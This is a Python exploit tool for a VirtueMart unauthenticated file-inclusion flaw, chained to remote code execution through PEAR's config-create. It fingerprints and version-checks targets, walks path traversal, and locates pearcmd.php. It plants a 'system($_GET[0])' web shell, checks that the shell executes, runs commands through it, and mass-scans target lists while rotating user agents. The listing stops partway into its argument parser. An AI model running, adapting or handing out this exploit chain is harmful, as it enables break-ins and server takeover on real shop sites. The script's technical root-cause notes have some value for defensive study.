#!/usr/bin/env python3
"""
CVE-2026-133335 — VirtueMart <= 4.8.7 unauthenticated local file inclusion (controller fallback)
               -> RCE via pearcmd.php config-create.

Root cause (components/com_virtuemart/virtuemart.php, VM 4.0.x - 4.8.7):

    $_controller = vRequest::getCmd('view', 0);          // 'view' wins, 'controller' is the fallback
    ...
    $_controller = vRequest::getCmd('controller', 'category');
    $_class      = 'VirtueMartController'.ucfirst($_controller);
    if (file_exists($basePath.'/controllers/'.$_controller.'.php')) {
        require ($basePath.'/controllers/'.$_controller.'.php');   // <-- unfiltered name
    }

getCmd() only runs FILTER_SANITIZE_SPECIAL_CHARS + strip_tags, which leave `../` and `/` untouched,
so the name walks out of the controllers/ directory. The sink appends a literal ".php", therefore
only files that already end in .php can be included, and file_exists() gates every stream wrapper
(php://, data://) out — no log poisoning, no /proc/self/environ, no filter chains.

The live primitive is pearcmd.php (ships with PEAR on almost every distro/cPanel/Plesk PHP build):
it rebuilds argv from the raw query string (split on '+'), so `pear config-create <root> <file>`
writes an attacker-shaped PHP file whose <root> argument is echoed into a serialized config — and
because PHP web mode treats everything before `<?` as inline output, a `<?=system(...)?>` planted in
that argument executes as soon as the file is fetched.

Mitigation in 4.8.8+: vRequest::filterCmd() whitelists the name
    if (!is_string($name) || !preg_match('/^[A-Za-z0-9_]{1,25}$/', $name)) return false;
and the main controller `return false`s on a rejected name.

Prerequisites for the RCE leg (CVSS 4.0 AT:P):
  * register_argc_argv = 1  (PHP populates $_SERVER['argv'] from QUERY_STRING)
  * a reachable pearcmd.php (or peclcmd.php) on the filesystem
  * config-create able to write into a web-served directory
Without them the LFI still discloses file existence and can be used to execute existing PHP files.

Authorised use only. Reads nothing, writes nothing until you ask for `exploit`.
"""

from __future__ import annotations

import argparse
import gzip
import hashlib
import http.cookiejar
import http.client
import json
import os
import random
import re
import ssl
import string
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from concurrent.futures import ThreadPoolExecutor

TOOL_VERSION = "1.0"
VULN_MIN = (4, 0, 0)
VULN_MAX = (4, 8, 7)
TRAV = "../" * 10                      # over-shoot to / is harmless, the kernel normalises it
NOFILE_MARK = "No File available"      # literal string vmError() prints when file_exists() is false
DEFAULT_PAYLOAD = "<?=system($_GET[0]);?>"

PEAR_CANDIDATES = [
    "/usr/share/php/pearcmd",
    "/usr/local/lib/php/pearcmd",
    "/usr/share/pear/pearcmd",
    "/usr/local/share/pear/pearcmd",
    "/usr/lib/php/pearcmd",
    "/usr/local/lib/pear/pearcmd",
    "/usr/share/php/peclcmd",
    "/usr/local/lib/php/peclcmd",
    "/opt/plesk/php/8.5/share/pear/pearcmd",
    "/opt/plesk/php/8.4/share/pear/pearcmd",
    "/opt/plesk/php/8.3/share/pear/pearcmd",
    "/opt/plesk/php/8.2/share/pear/pearcmd",
    "/opt/plesk/php/8.1/share/pear/pearcmd",
    "/opt/plesk/php/8.0/share/pear/pearcmd",
    "/opt/plesk/php/7.4/share/pear/pearcmd",
    "/opt/cpanel/ea-php85/root/usr/share/pear/pearcmd",
    "/opt/cpanel/ea-php84/root/usr/share/pear/pearcmd",
    "/opt/cpanel/ea-php83/root/usr/share/pear/pearcmd",
    "/opt/cpanel/ea-php82/root/usr/share/pear/pearcmd",
    "/opt/cpanel/ea-php81/root/usr/share/pear/pearcmd",
    "/opt/cpanel/ea-php80/root/usr/share/pear/pearcmd",
    "/opt/cpanel/ea-php74/root/usr/share/pear/pearcmd",
    "/usr/local/cpanel/3rdparty/php/ea-php81/root/usr/share/pear/pearcmd",
    "/usr/local/cpanel/3rdparty/php/ea-php74/root/usr/share/pear/pearcmd",
    "/var/www/pear/pearcmd",
]

DOCROOT_CANDIDATES = [
    "/var/www/html",
    "/var/www",
    "/srv/www/htdocs",
    "/var/www/htdocs",
    "/usr/local/www",
    "/opt/lampp/htdocs",
]

UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 "
    "(KHTML, like Gecko) Version/17.6 Safari/605.1.15",
]

C_RESET, C_DIM, C_RED, C_GRN, C_YEL, C_CYN = "\033[0m", "\033[2m", "\033[31m", "\033[32m", "\033[33m", "\033[36m"


LOG_STREAM = None          # set to sys.stderr in --json mode so stdout stays machine-readable


def log(msg: str, level: str = "info") -> None:
    color = {"info": C_CYN, "ok": C_GRN, "warn": C_YEL, "bad": C_RED}.get(level, C_CYN)
    tag = {"info": "[*]", "ok": "[+]", "warn": "[!]", "bad": "[-]"}.get(level, "[*]")
    print(f"{color}{tag}{C_RESET} {msg}", file=LOG_STREAM or sys.stdout, flush=True)


def should_color() -> bool:
    """Colour only on a tty and never when NO_COLOR is set — otherwise every
    redirected log / pasted evidence file is full of escape codes."""
    return sys.stdout.isatty() and not os.environ.get("NO_COLOR")


def disable_color() -> None:
    global C_RESET, C_DIM, C_RED, C_GRN, C_YEL, C_CYN
    C_RESET = C_DIM = C_RED = C_GRN = C_YEL = C_CYN = ""


def vtuple(text: str):
    nums = re.findall(r"\d+", text or "")
    if len(nums) < 2:
        return None
    nums = [int(n) for n in nums[:3]]
    while len(nums) < 3:
        nums.append(0)
    return tuple(nums)


class Resp:
    __slots__ = ("status", "body", "headers", "url", "ms", "error")

    def __init__(self, status=0, body="", headers=None, url="", ms=0.0, error=""):
        self.status = status
        self.body = body
        self.headers = headers or {}
        self.url = url
        self.ms = ms
        self.error = error

    def __repr__(self):
        return f"<Resp {self.status} {len(self.body)}b {self.ms:.0f}ms {self.error}>"


class Http:
    """Minimal urllib client: cookies, optional proxy, TLS toggle, retries, jitter."""

    def __init__(self, timeout=20.0, insecure=False, proxy=None, delay=0.0, retries=2, retry_sleep=5):
        ctx = ssl.create_default_context()
        if insecure:
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
        self._ctx = ctx
        self._proxy = proxy
        handlers = [urllib.request.HTTPSHandler(context=ctx),
                    urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())]
        if proxy:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        self.opener = urllib.request.build_opener(*handlers)
        self._noredirect = None
        self.timeout = timeout
        self.delay = delay
        self.retries = retries
        self.retry_sleep = retry_sleep

    def _opener_noredirect(self):
        """3xx must be visible when the redirect IS the signal (canonical-host checks)."""
        if self._noredirect is None:
            class _NoRedirect(urllib.request.HTTPRedirectHandler):
                def redirect_request(self, req, fp, code, msg, headers, newurl):
                    return None
            handlers = [urllib.request.HTTPSHandler(context=self._ctx),
                        urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()),
                        _NoRedirect()]
            if self._proxy:
                handlers.append(urllib.request.ProxyHandler({"http": self._proxy, "https": self._proxy}))
            self._noredirect = urllib.request.build_opener(*handlers)
        return self._noredirect

    # dial-level failures that will never succeed on retry
    _FATAL = ("Connection refused", "Name or service not known", "No route to host",
              "Connection reset by peer", "certificate verify failed", "Invalid URL")

    @staticmethod
    def _clean_url(url):
        """A hostname split out of a BOM'd/CRLF'd target list can carry a newline or tab, and
        urllib raises InvalidURL *before* opening a socket. Strip it here so one bad line
        cannot abort a whole scan."""
        return url.replace("\r", "").replace("\n", "").replace("\t", "").strip()

    def get(self, url, headers=None, allow_redirect=True):
        url = self._clean_url(url)
        hdrs = {
            "User-Agent": random.choice(UA_POOL),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "identity",
            "Connection": "close",
        }
        if headers:
            hdrs.update(headers)
        opener = self.opener if allow_redirect else self._opener_noredirect()
        last = Resp(url=url)
        for attempt in range(self.retries + 1):
            if self.delay:
                time.sleep(self.delay + random.uniform(0, self.delay))
            t0 = time.time()
            try:
                req = urllib.request.Request(url, headers=hdrs)
                with opener.open(req, timeout=self.timeout) as r:
                    raw = r.read()
                    if r.headers.get("Content-Encoding", "").lower() == "gzip":
                        try:
                            raw = gzip.decompress(raw)
                        except OSError:
                            pass
                    body = raw.decode("utf-8", "replace")
                    return Resp(r.status, body, dict(r.headers), r.geturl(), (time.time() - t0) * 1000)
            except urllib.error.HTTPError as e:
                try:
                    raw = e.read()
                except Exception:
                    raw = b""
                return Resp(e.code, raw.decode("utf-8", "replace"), dict(e.headers or {}), url,
                            (time.time() - t0) * 1000, f"http {e.code}")
            except (ValueError, http.client.InvalidURL) as e:
                # a malformed authority / newline in the URL: retrying cannot help
                return Resp(url=url, ms=(time.time() - t0) * 1000, error=f"bad url: {e}")
            except Exception as e:  # URLError, timeout, TLS, reset
                msg = f"{type(e).__name__}: {e}"
                last = Resp(url=url, ms=(time.time() - t0) * 1000, error=msg)
                if any(f in msg for f in self._FATAL):
                    return last          # retrying a refused port only burns the timeout
                if attempt < self.retries:
                    time.sleep(self.retry_sleep)
        return last


class VirtueMart:
    def __init__(self, base_url, http=None, verbose=False):
        self.base = base_url.rstrip("/")
        self.http = http or Http()
        self.verbose = verbose
        self.index = self.base + "/index.php"
        self.oracle = "unknown"      # marker | differential | broken
        self.baseline_body = ""
        self.docroot_depth = None    # how many ../ from controllers/ up to the Joomla root
        self.docroot = None
        self._good_prefix = None
        self.version = None

    # ---------------- raw request helpers ----------------
    def ctl(self, controller, extra_params="", timeout=None):
        """Fire the component with a raw (NOT percent-encoded) controller string."""
        q = "option=com_virtuemart&controller=" + controller
        if extra_params:
            q += "&" + extra_params
        url = self.index + "?" + q
        if self.verbose:
            log(f"GET {url}", "info")
        return self.http.get(url)

    # ---------------- fingerprint ----------------
    def fingerprint(self):
        r = self.http.get(self.base + "/components/com_virtuemart/virtuemart.php")
        if r.error and not r.status:
            return False, f"unreachable: {r.error}"
        present = "Direct Access to virtuemart.php is not allowed" in r.body
        evidence = f"{r.status} {len(r.body)}b"
        if not present and r.status:
            r2 = self.ctl("category")
            present = "vmError" in r2.body or "VirtueMart" in r2.body or "virtuemart" in r2.body.lower()
            evidence += f" | dispatch fallback {r2.status} {len(r2.body)}b"
        return present, evidence

    def detect_version(self):
        """The admin component manifest is normally web-readable and carries the release number.
        A front-end module manifest is the fallback: it survives when /administrator is protected
        and it carries the same <version> tag (verified against the shipped module XML)."""
        paths = [
            "/administrator/components/com_virtuemart/virtuemart.xml",
            "/administrator/components/com_virtuemart/version.php",
            "/modules/mod_virtuemart_cart/mod_virtuemart_cart.xml",
            "/modules/mod_virtuemart_product/mod_virtuemart_product.xml",
        ]
        for p in paths:
            r = self.http.get(self.base + p)
            if r.status != 200 or not r.body:
                continue
            m = re.search(r"<version[^>]*>([^<]+)</version>", r.body)
            if m:
                v = m.group(1).strip()
                self.version = v
                return v, f"{p} -> {v}"
            m = re.search(r"RELEASE\s*=\s*'([^']+)'", r.body)
            if m:
                self.version = m.group(1)
                return self.version, f"{p} -> RELEASE {self.version}"
        return None, "manifest not web-readable (blocked, or admin dir protected)"

    def version_verdict(self):
        t = vtuple(self.version)
        if not t:
            return "unknown", "version undetermined"
        if VULN_MIN <= t <= VULN_MAX:
            return "vulnerable", f"{self.version} is inside 4.0.0-4.8.7"
        if t < VULN_MIN:
            return "old", f"{self.version} predates the affected range (controller code still unfiltered -> likely vulnerable)"
        return "patched", (f"{self.version} >= 4.8.8 by manifest — confirm with the traversal canary: "
                           f"the vendor's current security release is 4.8.10, so 4.8.8/4.8.9 are not "
                           f"proven fixed by version alone")

    # ---------------- existence oracle ----------------
    def calibrate(self):
        """Establish what a definitely-absent controller looks like."""
        marker = "vmnope" + "".join(random.choices(string.ascii_lowercase, k=8))
        r = self.ctl(marker)
        self.baseline_body = r.body
        if NOFILE_MARK in r.body:
            self.oracle = "marker"
            return self.oracle, "vmError marker visible"
        # marker suppressed (display_errors off / error queue hidden) -> differential fallback
        r2 = self.ctl(marker + "b")
        n1 = self._normalise(r.body, marker)
        n2 = self._normalise(r2.body, marker + "b")
        if n1 != n2:
            self.oracle = "differential"
            return self.oracle, "error output suppressed; using body differential"
        self.oracle = "broken"
        return self.oracle, "responses are identical for absent controllers — oracle unusable"

    @staticmethod
    def _normalise(body, token):
        body = body.replace(token, "")
        body = re.sub(r"[0-9a-f]{8,}", "", body)
        body = re.sub(r"\s+", " ", body)
        return hashlib.md5(body.encode("utf-8", "replace")).hexdigest()

    def abs_prefix(self, docroot=None):
        """`../` count that lands exactly on / from controllers/ in the component tree.

        docroot/components/com_virtuemart/controllers/ -> 3 hops to docroot, then one per
        docroot segment. Getting this wrong silently reads as "file absent"."""
        docroot = docroot or self.docroot
        if not docroot:
            return None
        segs = [s for s in docroot.strip("/").split("/") if s]
        return "../" * (3 + len(segs))

    def exists(self, abs_path_noext, prefix=None, sweep=True, confirm=True):
        """True if <abs_path_noext>.php resolves on the target filesystem.

        Returns True/False, or None when the response oracle can never tell the two apart
        (self.oracle == 'broken'): a None must be reported as UNKNOWN, never as 'absent' or
        'present'. A weak hit is re-requested once — length jitter (nonces, timestamps, ads)
        otherwise turns every probe into a false 'EXISTS'.
        """
        if self.oracle == "broken":
            return None, None
        base = prefix or self.abs_prefix() or TRAV
        cands = [base]
        if sweep:
            for delta in (-2, -1, 1, 2):
                n = base.count("../") + delta
                if n >= 3:
                    cands.append("../" * n)
        r = None
        for pre in cands:
            probe = pre + abs_path_noext.lstrip("/")
            r = self.ctl(probe)
            if not self._classify(r, abs_path_noext):
                continue
            if confirm:
                r2 = self.ctl(probe)
                if not self._classify(r2, abs_path_noext):
                    continue          # differs only because the page jitters
                r = r2
            self._good_prefix = pre
            return True, r
        return False, r

    def _classify(self, r, probe):
        low = r.body.lower()
        if NOFILE_MARK in r.body:
            return False
        for needle in ("fatal error", "parse error", "cannot redeclare", "cannot declare class",
                       "uncaught error", "uncaught exception"):
            if needle in low:
                return True
        # structural differential: strip the probe token and every run of digits, then compare
        # against the calibrated miss page. A differing ADMIN body is not a hit on its own, so
        # require the normalised bodies to differ by more than a trivial amount.
        n_probe = self._strip_noise(r.body, probe)
        n_base = self._strip_noise(self.baseline_body, probe)
        if n_probe != n_base and abs(len(n_probe) - len(n_base)) > 32:
            return True
        return r.status >= 500 and r.status != 404

    @staticmethod
    def _strip_noise(body, probe):
        name = (probe.split("/")[-1] or "").strip()
        if name:
            body = body.replace(name, "")
        body = re.sub(r"\d{4,}", "", body or "")
        return re.sub(r"\s+", " ", body).strip()

    def name_rejected(self, ctl="../../../../etc/hostname"):
        """4.8.8+ signature: filterCmd returns false and the component returns before printing.

        A traversal name that produces an empty 200 while an alphanumeric name still reaches
        vmError means the whitelist is active — the LFI is closed regardless of file layout."""
        r = self.ctl(ctl)
        return (r.status in (200, 204) and not r.body.strip()), r

    def find_docroot_depth(self, max_depth=10):
        """Relative ../ walk onto administrator/components/com_virtuemart/helpers/config.php.

        Three signals, in priority order — a generic 'Fatal error' is NOT one of them, because the
        handle_404 fallback throws its own fatal on every miss:
          1. 'Cannot declare class VmConfig' / 'Cannot redeclare' — the double include actually ran
          2. an empty body at one depth while other depths returned the vmError miss page
             (display_errors off: the redeclare fatal aborts before anything is printed)
          3. every traversal name silently rejected -> filterCmd whitelist, host is patched
        Returns ("patched", None) for signal 3."""
        target = "administrator/components/com_virtuemart/helpers/config"
        rejected, rj = self.name_rejected()
        hits, misses = [], 0
        for depth in range(1, max_depth + 1):
            r = self.ctl("../" * depth + target)
            if re.search(r"cannot (re)?declare class\s+['\"]?vmconfig", r.body, re.I):
                self.docroot_depth = depth
                return depth, r
            if NOFILE_MARK in r.body:
                misses += 1
                continue
            hits.append((depth, r))
        # patched host: the name never reaches the sink, so NO miss page is ever rendered —
        # every traversal depth returns an empty body and misses stays 0.
        if rejected and misses == 0 and (not hits or all(not r.body.strip() for _, r in hits)):
            return "patched", rj
        for depth, r in hits:
            if not r.body.strip() or len(r.body) < 40:
                if misses:                    # neighbours proved the request path works
                    self.docroot_depth = depth
                    return depth, r
        return None, None

    def derive_docroot(self):
        """vmError leaks the absolute component path: `on base path /a/b/components/com_virtuemart`."""
        m = None
        if self.baseline_body:
            m = re.search(r'on base path\s+"?([^"\s<]+)', self.baseline_body)
        if not m:
            for depth in range(1, 6):
                r = self.ctl("../" * depth + "administrator/components/com_virtuemart/helpers/nope")
                m = re.search(r'on base path\s+"?([^"\s<]+)', r.body)
                if m:
                    break
        if not m:
            return None
        base = m.group(1).rstrip("/")
        if "/components/com_virtuemart" in base:
            self.docroot = base.split("/components/com_virtuemart")[0]
        elif "/administrator/components/com_virtuemart" in base:
            self.docroot = base.split("/administrator/components/com_virtuemart")[0]
        return self.docroot

    # ---------------- pear ----------------
    def find_pearcmd(self, candidates=None, threads=6):
        cands = candidates or PEAR_CANDIDATES
        hits = []

        def probe(p):
            ok, r = self.exists(p)
            return (p, ok, r)

        with ThreadPoolExecutor(max_workers=threads) as ex:
            for p, ok, r in ex.map(probe, cands):
                if ok is None:
                    log("existence oracle unusable — cannot claim pearcmd present or absent", "warn")
                    return []
                if ok:
                    log(f"pearcmd present: {p}.php", "ok")
                    hits.append(p)
                elif self.verbose:
                    log(f"absent: {p}.php", "info")
        return hits

    def pear_write(self, pearcmd_abs, target_abs, payload=DEFAULT_PAYLOAD):
        """pear config-create <root> <file> — <root> is serialised into the written file."""
        prefix = getattr(self, "_good_prefix", None) or self.abs_prefix() or TRAV
        # argument separator for argv is '+'; '&' inside the raw query string is preserved
        q = ("option=com_virtuemart&controller=" + prefix + pearcmd_abs.lstrip("/") +
             "&+config-create+/&/" + payload + "+" + target_abs)
        url = self.index + "?" + q
        if self.verbose:
            log(f"GET {url}", "info")
        return self.http.get(url)

    # ---------------- shell ----------------
    def shell_run(self, shell_url, cmd, param="0"):
        # tolerate a shell URL that already carries its own parameter template
        base = re.sub(r"[?&]" + re.escape(param) + r"=[^&]*", "", shell_url)
        url = base + ("&" if "?" in base else "?") + urllib.parse.urlencode({param: cmd})
        return self.http.get(url)

    def verify_shell(self, shell_url, expect=None):
        """A static serve would echo the command back; a real exec returns computed output.

        The canary alone is not proof: any page that reflects the request URI (404 pages, WAF
        blocks, search results) contains the canary verbatim. Make the response depend on
        arithmetic the server has to evaluate, then require the *result* and the absence of any
        unexpanded `$((` in the body.
        """
        canary = "vm" + "".join(random.choices(string.hexdigits.lower(), k=8))
        a, b = random.randint(1000, 9999), random.randint(1000, 9999)
        cmd = f"echo {canary}$(({a}+{b}))"
        want = f"{canary}{a + b}"
        r = self.shell_run(shell_url, cmd)
        body = r.body or ""
        if want in body and "$((" not in body:
            return True, body
        return False, body[:400]


def url_candidates(base_url, docroot, filename):
    """Map an absolute filesystem path back to a URL by trying the plausible mount points."""
    parsed = urllib.parse.urlsplit(base_url)
    base_path = parsed.path.rstrip("/")
    out = []
    for p in [f"{base_path}/{filename}", f"/{filename}"]:
        if p not in out:
            out.append(p)
    # if the app lives in a subdirectory of the docroot, walk the tail of docroot
    parts = [x for x in docroot.strip("/").split("/") if x]
    for i in range(1, len(parts)):
        cand = "/" + "/".join(parts[i:]) + "/" + filename
        if cand not in out:
            out.append(cand)
    return [urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, p, "", "")) for p in out]


def build_http(args):
    return Http(timeout=args.timeout, insecure=args.insecure, proxy=args.proxy,
                delay=args.delay, retries=args.retries)


# --------------------------------------------------------------------------- commands

def cmd_check(args):
    global LOG_STREAM
    if getattr(args, "json", False):
        LOG_STREAM = sys.stderr          # keep stdout parseable: `vm_lfi.py check --json | jq`
        disable_color()
    http = build_http(args)
    vm = VirtueMart(args.url, http, args.verbose)
    log(f"target {vm.base}")
    present, ev = vm.fingerprint()
    log(f"com_virtuemart present: {present} ({ev})", "ok" if present else "bad")
    if not present:
        log("component not detected — is this a Joomla site with VirtueMart installed?", "bad")
        return 2

    ver, ver_ev = vm.detect_version()
    log(f"version: {ver or 'unknown'}  [{ver_ev}]")
    verdict, why = vm.version_verdict()
    log(f"verdict: {verdict} — {why}", {"vulnerable": "bad", "patched": "ok"}.get(verdict, "warn"))

    mode, mode_ev = vm.calibrate()
    log(f"existence oracle: {mode} ({mode_ev})", "ok" if mode != "broken" else "warn")

    if mode != "broken":
        depth, r = vm.find_docroot_depth()
        if depth == "patched":
            log("traversal name rejected outright — filterCmd whitelist active (>= 4.8.8)", "ok")
            verdict = "patched"
        elif depth:
            log(f"traversal confirmed: {depth}x '../' reaches the Joomla root", "ok")
            ev = re.findall(r"Cannot (?:re)?declare class [^<\n]{0,60}", r.body)
            if ev:
                log(f"  evidence: {ev[0]}")
            else:
                log("  evidence: include side-effect (response truncated vs miss page)")
        else:
            log("traversal canary did not fire (custom admin path, or helpers/config.php missing)", "warn")

        docroot = vm.derive_docroot()
        log(f"docroot from error leak: {docroot or 'not disclosed'}")

        if args.find_pear:
            hits = vm.find_pearcmd(threads=args.threads)
            if not hits:
                log("no pearcmd.php found in the candidate list — RCE leg needs another include gadget", "warn")
            else:
                log(f"RCE leg available via: {', '.join(h + '.php' for h in hits)}", "ok")

    print(json.dumps({
        "target": vm.base, "component_present": present, "version": ver, "verdict": verdict,
        "oracle": mode, "docroot_depth": vm.docroot_depth, "docroot": vm.docroot,
    }, indent=2))
    # exit contract for automation: 0 = LFI proven, 6 = patched, 3 = inconclusive, 2 = not VirtueMart
    if verdict == "patched" and vm.docroot_depth is None:
        return 6
    if vm.docroot_depth is None and not args.find_pear:
        return 3
    return 0


def cmd_exists(args):
    http = build_http(args)
    vm = VirtueMart(args.url, http, args.verbose)
    mode, _ = vm.calibrate()
    if mode == "broken":
        log("oracle unusable on this host — every path would read as a guess; aborting", "bad")
        return 3
    for p in args.path:
        ok, r = vm.exists(p)
        if ok is None:
            print(f"{'UNKNOWN':7} {p}.php   (oracle unusable)")
        else:
            print(f"{'EXISTS' if ok else 'absent':7} {p}.php   ({r.status}, {len(r.body)}b)")
    return 0


def cmd_exploit(args):
    http = build_http(args)
    vm = VirtueMart(args.url, http, args.verbose)
    log(f"target {vm.base}")

    present, ev = vm.fingerprint()
    if not present:
        log("com_virtuemart not detected", "bad")
        return 2

    mode, mode_ev = vm.calibrate()
    log(f"oracle: {mode} ({mode_ev})")
    if mode == "broken":
        log("cannot distinguish include from non-include; aborting rather than blind-firing", "bad")
        return 3

    depth, r = vm.find_docroot_depth()
    if depth == "patched":
        log("name filter rejects traversal — host is patched (>= 4.8.8). Nothing to exploit.", "bad")
        return 6
    if depth:
        log(f"LFI confirmed at depth {depth}", "ok")
    elif not args.force:
        log("traversal canary silent — pass --force to continue anyway", "warn")
        return 3

    docroot = args.webroot or vm.derive_docroot()
    if docroot:
        vm.docroot = docroot          # abs_prefix() depends on it; --webroot must set it too
        log(f"docroot: {docroot}")
    else:
        log("docroot not disclosed; probing common roots", "warn")
        for cand in DOCROOT_CANDIDATES:
            ok, _ = vm.exists(cand + "/configuration")
            if ok is None:
                log("existence oracle unusable — pass --webroot instead of probing blindly", "bad")
                return 3
            if ok:
                docroot = vm.docroot = cand
                log(f"docroot probed: {docroot}", "ok")
                break
    if not docroot:
        log("no docroot — supply --webroot (absolute path of the Joomla root)", "bad")
        return 3

    if args.pearcmd:
        pear = [args.pearcmd.rstrip(".php").rstrip(".")]
        log(f"pearcmd forced: {pear[0]}.php")
    else:
        pear = vm.find_pearcmd(threads=args.threads)
    if not pear:
        log("pearcmd.php not found — LFI is real but no config-create gadget; try --pearcmd", "bad")
        return 4

    name = args.shell_name or ("vm" + "".join(random.choices(string.ascii_lowercase, k=6)) + ".php")
    if not name.endswith(".php"):
        # the write lands at exactly this path: without the .php suffix the server serves the
        # file as static text and the sink's own '.php' append happens only for the include check
        name += ".php"
        log(f"  --shell-name completed to {name} (an extension-less write is served as static text)", "warn")
    if not re.fullmatch(r"[A-Za-z0-9._-]{1,64}", name):
        log(f"--shell-name {name!r} is not a safe filename", "bad")
        return 3
    payload = args.payload
    written, attempted = [], []
    for target_dir in [docroot, docroot + "/tmp", docroot + "/cache", docroot + "/images", docroot + "/media"]:
        target = target_dir.rstrip("/") + "/" + name
        attempted.append(target)
        log(f"config-create -> {target}")
        r = vm.pear_write(pear[0], target, payload)
        ok, _ = vm.exists(target[:-4])
        if ok is None:
            log("  existence oracle unusable — cannot tell whether config-create wrote the file", "warn")
            continue
        if not ok:
            log(f"  not written (status {r.status}, {len(r.body)}b) — likely register_argc_argv=Off "
                f"or the directory is not writable", "warn")
            continue
        log(f"  file present on disk", "ok")
        for url in url_candidates(vm.base, docroot, name):
            ok2, out = vm.verify_shell(url)
            if ok2:
                log(f"RCE confirmed: {url}", "ok")
                written.append(url)
                payload_url = url
                break
        else:
            log("  written but not reachable over HTTP (check the URL mapping / open_basedir)", "warn")
            log(f"  leaves {target} on disk — remove it with --path {target}", "warn")
            continue
        break

    if not written:
        log("chain incomplete: no executing shell", "bad")
        if attempted:
            log(f"  possibly written, unverified: {', '.join(attempted)}", "warn")
        return 5

    url = written[0]
    r = vm.shell_run(url, "id; php -v 2>/dev/null | head -1; pwd")
    print(f"\n{C_GRN}--- remote id ---{C_RESET}\n{r.body.strip()[:600]}\n")
    print(f"shell: {url}?0=<command>")
    print(f"cleanup: {sys.argv[0]} clean --url {vm.base} --shell {url}")
    return 0


def cmd_cmd(args):
    http = build_http(args)
    vm = VirtueMart(args.url, http, args.verbose)
    r = vm.shell_run(args.shell, args.cmd)
    print(r.body)
    return 0 if r.status == 200 else 1


def cmd_clean(args):
    """Delete a written shell. The payload is `<?=system()?>` (a shell command, not PHP code),
    so removal goes through rm/find — never through unlink(__FILE__).

    Gate on EXECUTION, not on the file's source text: a written shell that runs returns the
    command output (the source, and therefore the `#PEAR_Config` banner, never reaches the
    response), so a source-string check refuses to clean a live shell and only ever matches a
    dead static serve.
    """
    http = build_http(args)
    vm = VirtueMart(args.url, http, args.verbose)
    url = args.shell.split("?")[0]
    name = url.rsplit("/", 1)[-1]
    if not re.fullmatch(r"[A-Za-z0-9._-]{1,64}", name):
        log(f"refusing to build a shell command from {name!r}", "bad")
        return 1
    if args.path and not re.fullmatch(r"/?[A-Za-z0-9._/+ -]{1,255}", args.path):
        log(f"refusing unsafe --path {args.path!r}", "bad")
        return 1

    live, _ = vm.verify_shell(url)
    if not live:
        log(f"{url} does not execute our payload — nothing to clean (or already gone)", "warn")
        return 0

    if args.path:
        cmds = [f"rm -f {args.path}"]
    else:
        # search upward a few levels from the document root the app runs in
        cmds = [f"find . -maxdepth 4 -name {name} -delete 2>/dev/null",
                f"rm -f {name}"]

    for c in cmds:
        vm.shell_run(url, c)
        r2 = http.get(url)
        still_exec, _ = vm.verify_shell(url)
        if r2.status == 404 or not still_exec:
            log(f"shell removed via `{c}` — verified 404/clean", "ok")
            return 0

    log("still present after rm/find — delete manually", "bad")
    print(f"  manual: {name} under the Joomla webroot")
    return 1


def read_target_list(path):
    """Read a target list the way operators actually write one.

    PowerShell redirects (`> run.log`) land as UTF-16LE, exports from a CSV carry a UTF-8 BOM,
    and Windows editors leave CRLF. A BOM left on the first URL makes it unparseable and the
    target silently disappears from the run, so decode explicitly and strip it.
    """
    raw = open(path, "rb").read()
    if raw[:2] in (b"\xff\xfe", b"\xfe\xff"):
        text = raw.decode("utf-16", "replace")
    else:
        text = raw.decode("utf-8-sig", "replace")
    out, seen = [], set()
    for line in text.splitlines():
        line = line.replace("\ufeff", "").strip()
        if not line or line.startswith("#"):
            continue
        # a line copied out of a previous run's output ("https://h  no-virtuemart") or a CSV has
        # trailing columns; the target is the first whitespace-delimited field
        first = line.split()[0].strip(",")
        if not re.match(r"^(https?://)?[A-Za-z0-9_.:\[\]/-]+$", first):
            log(f"skipping unparseable target line: {line[:60]!r}", "warn")
            continue
        if "://" not in first:
            first = "https://" + first
        host = urllib.parse.urlsplit(first).hostname or ""
        if host in ("", "not", "none") or ("." not in host and host not in ("localhost",) and not host.startswith("127.")):
            log(f"skipping target without a resolvable host: {line[:60]!r}", "warn")
            continue
        first = first.rstrip("/")
        if first.lower() not in seen:
            seen.add(first.lower())
            out.append(first)
    return out


def cmd_scan(args):
    http = build_http(args)
    try:
        targets = read_target_list(args.file)
    except OSError as e:
        log(f"cannot read {args.file}: {e}", "bad")
        return 2
    if not targets:
        log(f"{args.file} contains no targets", "bad")
        return 2

    stats = {"virtuemart": 0, "vulnerable": 0, "closed": 0, "error": 0}
    for t in targets:
        try:
            vm = VirtueMart(t, http)
            present, _ = vm.fingerprint()
            if not present:
                print(f"{t:50} no-virtuemart")
                stats["error"] += 1
                continue
            stats["virtuemart"] += 1
            ver, _ = vm.detect_version()
            verdict, _ = vm.version_verdict()
            mode, _ = vm.calibrate()
            depth, _ = vm.find_docroot_depth()
            if depth == "patched":
                lfi = "closed"
                stats["closed"] += 1
            elif depth:
                lfi = "yes"
                stats["vulnerable"] += 1
            else:
                lfi = "unknown"
            print(f"{t:50} vm={ver or '?':10} {verdict:10} lfi={lfi}")
        except KeyboardInterrupt:
            raise
        except Exception as e:
            stats["error"] += 1
            print(f"{t:50} error {type(e).__name__}: {e}"[:200])
        if args.delay:
            time.sleep(args.delay)

    print(f"\nselesai: {len(targets)} target | virtuemart={stats['virtuemart']} "
          f"lfi_terbuka={stats['vulnerable']} patched={stats['closed']} "
          f"tidak_terjangkau={stats['error']}")
    # non-zero when nothing answered at all, so a dead list cannot read as a clean pass
    return 1 if stats["virtuemart"] == 0 else 0


def main(argv=None):
    p = argparse.ArgumentParser(
        prog="vm_lfi.py",
        description="CVE-2026-133335 VirtueMart <=4.8.7 unauth LFI -> RCE (pearcmd config-create)",
        epilog="authorised targets only; check first, exploit second",
    )
